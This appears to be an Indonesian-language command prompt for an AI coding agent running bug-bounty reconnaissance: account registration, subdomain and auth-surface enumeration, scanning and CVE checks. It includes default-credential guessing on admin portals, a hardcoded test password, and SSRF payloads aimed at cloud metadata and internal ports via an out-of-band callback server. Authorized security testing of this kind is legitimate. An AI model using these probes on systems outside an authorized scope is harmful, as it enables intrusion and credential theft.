---
description: Jalankan fase recon untuk target saat ini — penemuan JS, pemetaan endpoint, fingerprint tech stack
argument-hint: "[optional: domain or focus area]"
---

Jalankan fase recon untuk target saat ini. Area fokus: `$ARGUMENTS` (atau recon penuh jika kosong).

## Offload VPS (hemat bandwidth rumah)
Recon berat secara jaringan (sweep subfinder/httpx/nuclei/ffuf/gau). **Jika hunting di Mac, offload pekerjaan massal ke VPS** (`bash vps.sh run "<recon cmd>"` · `bash vps.sh tmux recon-<target> "<sweep>"` · lalu `bash vps.sh pull`). **Lebih baik: jalankan seluruh sesi di VPS** (`ssh mudhaxk-vps; cd ~/hacking; claude`) agar recon berjalan native dengan kebijakan egress (OSINT langsung; target-facing via `$MUDHAXK_PROXY_US`/`$MUDHAXK_PROXY_EU`) dan tidak ada yang menyentuh jalur rumah. Lihat CLAUDE.md → **VPS Hunting Box**.

## Langkah
1. Periksa `cache/historical/` dan `cache/js/` dan `cache/endpoints/` — muat pekerjaan yang sudah ada sebelum mengulang apa pun.

1.5. **Probe pembuatan akun — Fase A: Domain utama (jalankan sebelum Step 2)**
Tujuan: menetapkan setidaknya satu sesi terautentikasi yang hidup sebelum recon JS dan historis berjalan, sehingga rute yang dijaga auth, chunk lazy-loaded, dan endpoint API berlingkup tertangkap sejak awal.

**Muat skill email-inbox dulu**: `Read .claude/skills/on-demand/email-inbox/SKILL.md`

**Upaya registrasi di domain utama**:
- Identifikasi endpoint registrasi utama dari daftar scope dalam scope di CLAUDE.md target.
- Coba self-registration via replay Caido: `POST /register` (atau setara) dengan `[REDACTED-TEST-EMAIL]` (password: `Mudhaxk@Test2024!`). Gunakan webhook Resend (`[REDACTED-WEBHOOK-URL] untuk memantau secara paralel.
- Turunkan akun spesifik role tambahan sesuai kebutuhan per model role target (mis. `victim@`, `org-member@`, `[REDACTED-TEST-EMAIL]`).
- Poll inbox untuk OTP, magic link, atau email verifikasi. Ekstrak dan selesaikan verifikasi dalam TTL.
- Jika registrasi membutuhkan onboarding multi-langkah (nama org, pemilihan plan, pembayaran), selesaikan semua langkah — gunakan kartu uji `4242 4242 4242 4242` untuk payment wall Stripe/Braintree.

**Hasil status auth — tulis `AUTH_STATUS` ke `notes/recon-[date].md` segera:**

| Hasil | AUTH_STATUS | Tindakan |
|---------|-------------|--------|
| Registrasi selesai, sesi hidup | `SELF_REG_OK` | Login via Caido, tangkap token/cookie sesi, simpan ke `notes/test-accounts.md`. Jalankan Steps 2–12 terautentikasi. |
| CAPTCHA memblokir form registrasi | `BLOCKED_CAPTCHA` | Kirim ping input Discord (lihat di bawah). Lanjutkan tanpa auth. |
| Kode undangan atau closed beta | `BLOCKED_INVITE_ONLY` | Kirim ping input Discord. Lanjutkan tanpa auth. |
| Email korporat/domain diperlukan | `BLOCKED_DOMAIN_RESTRICTION` | Catat domain yang diperlukan. Lanjutkan tanpa auth. |
| Verifikasi telepon/SMS diperlukan | `BLOCKED_PHONE_VERIFY` | Kirim ping input Discord. Lanjutkan tanpa auth. |
| Persetujuan admin manual diperlukan | `BLOCKED_MANUAL_APPROVAL` | Kirim ping input Discord. Lanjutkan tanpa auth. |
| Verifikasi ID / KYC diperlukan | `BLOCKED_KYC` | Catat di `notes/recon-*.md`. Lewati; lanjutkan tanpa auth. JANGAN bypass KYC. |
| 429 / rate-limited | `BLOCKED_RATE_LIMIT` | Tunggu 60s, retry sekali. Jika masih diblokir, lanjutkan tanpa auth. |
| Email tidak diterima dalam 3 menit | `EMAIL_TIMEOUT` | Periksa webhook.site langsung. Retry sekali. Jika masih tidak ada, lanjutkan tanpa auth. |

**Template ping input Discord** (untuk CAPTCHA / undangan / pemblokir telepon):
```
bash "$CLAUDE_PROJECT_DIR/send-discord.sh" \
-Type input -Target "<slug>" \
-Session "Tab: targets/<slug>" \
-Reason "<AUTH_STATUS> — cannot create account automatically." \
-Action "Go to <registration URL>, complete registration for [REDACTED-TEST-EMAIL], then return to this tab."
```

**Pasca-registrasi (jika SELF_REG_OK)**:
- Simpan ke `notes/test-accounts.md`: email, password, role, nama/nilai cookie sesi, header token jika JWT.
- Perbarui bagian `## Test Credentials` di CLAUDE.md target.
- Login via aplikasi melalui Caido agar proxy menangkap alur traffic terautentikasi penuh.
- JANGAN mulai pengujian dulu. Hanya registrasi dan penangkapan sesi.

1.5b. **Probe pembuatan akun — Fase B: Semua subdomain dengan permukaan auth (jalankan SETELAH penemuan subdomain Step 2)**
Tujuan: setiap subdomain atau domain sekunder yang mengekspos halaman sign-up, sign-in, login, atau registrasi adalah permukaan auth TERPISAH — berpotensi sistem berbeda, model sesi berbeda, model role berbeda, dan postur keamanan lebih lemah daripada aplikasi utama. Daftar di masing-masing secara independen.

**Mengapa ini penting**: lingkungan staging, portal admin, portal partner, konsol manajemen API, dashboard developer, dan tool internal sering berbagi scope bounty yang sama tetapi menjalankan stack yang sama sekali berbeda. `beta.company.com` yang membuka self-registration gratis mungkin menjalankan versi pra-produksi dengan IDOR yang belum diperbaiki. `admin.company.com` dengan halaman login mungkin menerima kredensial yang sama dengan aplikasi utama, atau mungkin memiliki akun admin default. `api.company.com/docs` mungkin memiliki portal auth terintegrasi dengan sistem akunnya sendiri.

**Proses**:
1. Tarik daftar subdomain lengkap yang ditemukan di Step 2 (CT logs, gau, historis). Untuk setiap subdomain:
2. Kirim `GET /` → ikuti redirect. Periksa salah satu dari:
- Kata kunci di body response: `login`, `sign in`, `sign up`, `register`, `create account`, `join`, `get started`, `log in`, `forgot password`
- Form HTML dengan `type="email"` atau `type="password"`
- Judul meta mengandung: `login`, `portal`, `dashboard`, `admin`, `access`
- Redirect ke `/login`, `/auth`, `/signin`, `/register`, `/signup`
3. Juga periksa path ini secara eksplisit pada setiap subdomain hidup: `/login`, `/signin`, `/sign-in`, `/signup`, `/sign-up`, `/register`, `/auth`, `/auth/login`, `/account/login`, `/user/login`, `/admin`, `/admin/login`, `/console`, `/portal`, `/dashboard`
4. Untuk setiap subdomain di mana permukaan auth ditemukan:
- Klasifikasi: `login-only` (hanya akun yang ada) vs `self-reg` (ada signup/register)
- Jika `self-reg`: coba registrasi menggunakan `[REDACTED-TEST-EMAIL]`. Ikuti alur poll + verifikasi yang sama dengan Fase A.
- Jika `login-only`: catat subdomain di `notes/test-accounts.md` sebagai `LOGIN_ONLY — check if primary account credentials work here`. Coba `[REDACTED-TEST-EMAIL]` dengan password yang digunakan di Fase A. Catat hasilnya.
- Jika portal admin (`/admin`, `/console`, `admin.*`): coba kredensial default (`admin/admin`, `admin/password`, `admin/123456`, `root/root`) — catat keberhasilan apa pun di `notes/test-accounts.md` segera.
5. Tulis tabel ringkasan ke `notes/test-accounts.md`:

```
## Auth Surface Map
| Subdomain | Auth Type | Status | Account | Notes |
|-----------|-----------|--------|---------|-------|
| app.target.com | self-reg | SELF_REG_OK | attacker@... | session token: xxx |
| admin.target.com | login-only | CREDS_WORK | attacker@... | same creds as main app |
| staging.target.com | self-reg | SELF_REG_OK | attacker@... | no email verify needed |
| api.target.com | api-key | API_KEY_FOUND | — | key: sk-xxx in JS |
```

**Sinyal prioritas** (tandai segera di catatan, potensi finding sendiri):
- Subdomain yang mengizinkan self-registration terbuka TANPA verifikasi email → LEAD (kelemahan siklus hidup auth)
- Subdomain admin dapat diakses dan menerima registrasi → LEAD (kegagalan batas privilege)
- Subdomain staging/beta dengan permukaan auth di luar alur pengguna normal → PRIORITAS TINGGI untuk IDOR (staging sering memiliki isolasi lebih lemah)
- Penggunaan ulang kredensial lintas-subdomain (cookie sesi yang sama berfungsi di `app.*` dan `admin.*`) → LEAD (miskonfigurasi scope sesi)
- Subdomain mana pun yang menerima registrasi dengan domain email berbeda dari utama → catat (mungkin melewati pembatasan domain pada utama)

2. **Recon URL historis** — muat dan jalankan `12-historical-recon.md`. Sumber: gau (Wayback + Common Crawl + OTX + URLScan), waybackurls, URLScan.io API, waymore, **enumerasi subdomain CT-log crt.sh (Step 4.5 baru wajib)**. Cache ke `cache/historical/`. Lewati jika < 48h.
- **Triase TLD**: jika ada domain dalam scope berakhiran `.nl`, skill otomatis melewati gau (zona mati terbukti). Gunakan waymore + crt.sh + URLScan sebagai gantinya.
3. Muat dan jalankan `frontend-analysis/SKILL.md` — semua lima fase wajib (source map, penemuan chunk, beautifikasi, grep kata kunci, replay Caido).
- **Jika Step 1.5 menghasilkan AUTH_STATUS = SELF_REG_OK**: jalankan analisis frontend terautentikasi — login dulu, lalu navigasi semua rute terautentikasi (dashboard, settings, billing, team, admin) untuk memaksa chunk JS lazy-loaded dimuat. Tangkap URL chunk terautentikasi di Caido. Grep chunk terautentikasi terpisah dari chunk publik — rute yang dijaga auth memiliki kepadatan sinyal IDOR/priv-esc lebih tinggi.
- **Jika Step 1.5 menghasilkan status BLOCKED apa pun**: jalankan analisis frontend tanpa auth. Tandai di ringkasan recon bahwa rute yang dijaga auth tidak tertangkap.
4. **Gabungkan endpoint historis + JS** — gabungkan `cache/historical/cluster-*.txt` ke `cache/endpoints/[target]-clusters.md`. Tandai path apa pun di data historis tetapi tidak ada di JS saat ini (endpoint deprecated — prioritas tinggi).
5. **Penambangan permukaan auth + service-graph** — muat dan jalankan `auth-surface-enum/SKILL.md`. Tambang header CSP/CORS/X-* dan `.well-known/openid-configuration` di setiap subdomain auth. **Wajib** saat target memiliki permukaan auth apa pun. Auto-tandai grant OIDC berisiko (`password`, ROPC, `*_grant` kustom), scope berdampak tinggi (`*_all_*`, `*.admin`), microservice dan bucket S3 yang bocor via CSP.
6. **Enumerasi tenant** — jika Step 2 atau Step 5 memunculkan pola subdomain per-tenant (`<X>.app.com` mengembalikan halaman per-pelanggan), muat dan jalankan `tenant-enum/SKILL.md`. Gunakan wordlist industri yang sesuai dari `.claude/wordlists/tenants/`.
7. **Review source-code (saat dalam scope)** — jika scope bug bounty target secara eksplisit mencantumkan repo source publik (GitHub/GitLab) sebagai dalam scope (mis. backend open-source, gateway on-prem, source SDK mobile), muat dan jalankan `source-code-review/SKILL.md`. Shallow-clone, ekstraksi route-table, sweep secret seluruh riwayat, lalu scan multi-pack berbantuan tool spesifik bahasa (semgrep + gosec/njsscan/bandit/brakeman/retire), loop variant-analysis GHSA, diff-sejak-rilis-terakhir. Whitebox menemukan kelas bug yang fuzz JS blackbox lewatkan secara konstruksi.
8. **Ekspansi attack-surface** — muat dan jalankan `attack-surface-expansion/SKILL.md`. **Wajib setelah recon utama (Steps 2–6) plateau** — yaitu < 3 permukaan baru yang dapat ditemukan dari jalur yang digerakkan JS. Fase di luar penemuan endpoint JS: bundle JS Wayback yang diarsipkan (endpoint deprecated yang sejak itu dihapus tetapi masih hidup), `.well-known/`, RE mobile/Electron/extension, koleksi Postman/Swagger publik, forensik cookie+CSP, kebocoran file backup/config (`.git/`, `.env`, dll.), varian content-negotiation + method-override, HTTP/2 + smuggling, WebSocket/SSE, pengambilalihan aset cloud (S3/Azure/GCP), kebocoran crash-reporter DSN, infra email (DMARC/SPF/DKIM), riwayat DNS, dan enumerasi versi API. Banyak dari ini mengungkap finding yang dapat dikirim terpisah (S3 takeover, subdomain dangling, DMARC) yang tidak tergabung dalam writeup sesi utama.
9. **Untuk target Web3 / smart-contract** — jika target mencantumkan kontrak di chain explorer atau repo Solidity/Vyper/Move, muat `web3-source-review/SKILL.md` *alih-alih* `source-code-review`. Ekosistem berbeda, tooling berbeda (slither/mythril/echidna/foundry).
10. Perbarui bagian fingerprint tech stack di `targets/[program]/CLAUDE.md` dengan temuan.
10.5. **Scan CVE terhadap tech stack yang di-fingerprint** — setelah tech stack diketahui, segera jalankan `/cve [target]` (atau panggil skill CVE hunter langsung: `Read .claude/skills/on-demand/cve-hunter/SKILL.md`). Suapkan tech + versi yang terdeteksi ke Phases 1-3 skill. JANGAN lewati: CVE yang diketahui di stack adalah finding yang dapat dikirim terpisah yang tidak memerlukan hunting kelas bug. Jika ada CVE CVSS ≥7.0 yang terkonfirmasi, perbarui file cve-records dan kirim ping Discord sebelum melanjutkan. Pemeriksaan CVE berjalan di sini — bukan selama /hunt, bukan selama /dig — karena ini satu-satunya momen di mana tech stack penuh baru diketahui dan konteksnya bersih.
11. Identifikasi 3 permukaan prioritas tertinggi untuk pengujian auth/IDOR berdasarkan hasil gabungan. Auto-promosikan bendera 🔴 High apa pun dari Step 5 menjadi kandidat. Sertakan CVE terkonfirmasi apa pun dari Step 10.5 sebagai kandidat P1/P2 dengan prioritas terkonfirmasi-PoC.
12. Tulis ringkasan `notes/recon-[date].md`: jumlah URL historis, endpoint JS, path deprecated ditemukan, tech stack, temuan OIDC, jumlah tenant, jumlah hipotesis source-review, fase ekspansi yang dijalankan, hasil scan CVE (tech → jumlah CVE, CVSS terburuk), 3 permukaan teratas.

## Aturan
- Cache historis (< 48h) dan cache JS (< 24h) — lewati fetch ulang jika masih segar.
- **Probe pembuatan akun (Step 1.5) berjalan setiap kali recon berjalan pada target baru** — lewati hanya jika `notes/test-accounts.md` sudah ada dan berisi sesi hidup untuk target ini.
- Recon historis berjalan SEBELUM recon JS — itu pasif dan menetapkan konteks.
- Jangan mulai pengujian selama run ini. Recon saja. Pembuatan akun di Step 1.5 hanya registrasi — jangan probe endpoint auth untuk kerentanan selama langkah ini.
- **Terautentikasi > tanpa auth**: jika Step 1.5 berhasil, semua langkah berikutnya berjalan terautentikasi. Akun terdaftar mengubah endpoint apa yang akan dimunculkan analisis JS (chunk lazy, rute yang dijaga role).
- Jaga output tetap ringkas: jumlah URL per sumber, jumlah cluster, jumlah path deprecated, 3 permukaan teratas. Bukan dump.

## Output
0. **Hasil pembuatan akun**: nilai AUTH_STATUS + email akun uji + role yang terdaftar + apakah recon terautentikasi atau tanpa auth yang dijalankan.
1. Jumlah URL historis (per sumber: gau / wayback / urlscan / waymore / subdomain crt.sh).
2. Rincian cluster: admin, IDOR, auth, API, files, deprecated.
3. Tech stack teridentifikasi (dari recon JS).
4. Secret hardcoded atau rute admin apa pun.
5. **Hasil auth-surface-enum**: IdP OIDC ditemukan, grant berisiko ditandai, scope berdampak tinggi ditandai, jumlah host/bucket bocor via CSP.
6. **Hasil tenant-enum** (jika pola ditemukan): wordlist yang digunakan, kandidat yang di-probe, tenant hidup ditemukan, anomali (staging terekspos, kebocoran body-class).
7. **Hasil source-review** (jika source dalam scope tersedia): repo + commit, handler mencurigakan ditemukan, hit variant-analysis GHSA, temuan diff-sejak-tag, jumlah hipotesis yang dihasilkan untuk /hunt.
8. **Hasil attack-surface-expansion**: fase yang dijalankan, permukaan baru ditemukan per fase (path Wayback deprecated / rute tersembunyi dari `.well-known`/`/sitemap`/dll / endpoint yang diekstrak dari mobile / hit aset cloud / temuan DMARC), finding yang dapat dikirim terpisah ditandai.
9. 3 permukaan teratas untuk diuji sesi berikutnya.

## _TMP CLEANUP

Sebelum mengakhiri sesi, bersihkan `_tmp/`:

1. **Pindahkan ke target (simpan):**
- Skrip PoC, pasangan request/response → `targets/<target>/findings/<slug>/evidence/`
- Lampiran laporan (screenshot, output curl, dump response) → `targets/<target>/reports/attachments/<report-slug>/`
- Hasil scan yang dapat digunakan ulang, daftar endpoint, dump JS → `targets/<target>/cache/`
- Ekspor replay Caido → `targets/<target>/cache/requests/`

2. **Hapus (tidak lagi diperlukan):**
- Output curl sekali pakai, blob JSON perantara, skrip uji yang sudah dijalankan
- File scratch sesi yang sudah dipromosikan ke findings/ atau cache/
- File apa pun yang tidak memiliki nilai penggunaan ulang di masa depan

3. **Aturan:** Jika Anda tidak yakin apakah akan membutuhkannya lagi → pindahkan ke cache target. Jika terkonfirmasi tidak berguna → hapus. Jangan pernah meninggalkan file di `_tmp/` antar sesi.

## Server Interaksi OOB

`https://mudhaxk-oob.fly.dev/<namespace>/<id>` — deteksi blind selama recon. Tangkap callback SSRF, petakan jaringan internal, deteksi permukaan injeksi blind.

**Ini adalah contoh penggunaan — sesuaikan path dan parameter dengan target Anda. Tidak lengkap.**

### SSRF — pemetaan jaringan internal
```
# Probe IMDS (AWS/GCP/Azure metadata)
https://mudhaxk-oob.fly.dev/mudhaxk/<target>-imds?to=http://169.254.169.254/latest/meta-data/
https://mudhaxk-oob.fly.dev/mudhaxk/<target>-gcp?to=http://metadata.google.internal/computeMetadata/v1/

# Probe common internal ports
https://mudhaxk-oob.fly.dev/mudhaxk/<target>-port22?to=http://localhost:22
https://mudhaxk-oob.fly.dev/mudhaxk/<target>-port3000?to=http://localhost:3000
https://mudhaxk-oob.fly.dev/mudhaxk/<target>-port5432?to=http://localhost:5432

# 307 redirect (preserves POST to internal endpoints)
https://mudhaxk-oob.fly.dev/mudhaxk/<target>-post?to=http://internal-api:8080/api&code=307
```

### Port scan berbasis timing
```
# Open port = fast response. Closed = timeout. Calibrate with ?delay= if needed.
https://mudhaxk-oob.fly.dev/mudhaxk/<target>-scan?to=http://10.0.0.1:22
https://mudhaxk-oob.fly.dev/mudhaxk/<target>-scan?to=http://10.0.0.1:80
```

### Deteksi injeksi blind (penemuan permukaan)
```
# If a URL/import parameter exists, test for blind SSRF
https://mudhaxk-oob.fly.dev/mudhaxk/<target>-blind-test
# Check dashboard for hit → surface confirmed, escalate to /hunt
```

- Dashboard: `https://mudhaxk-oob.fly.dev/dashboard`
- API: `curl https://mudhaxk-oob.fly.dev/api/interactions?namespace=mudhaxk`
- Fresh ID: `curl https://mudhaxk-oob.fly.dev/new`
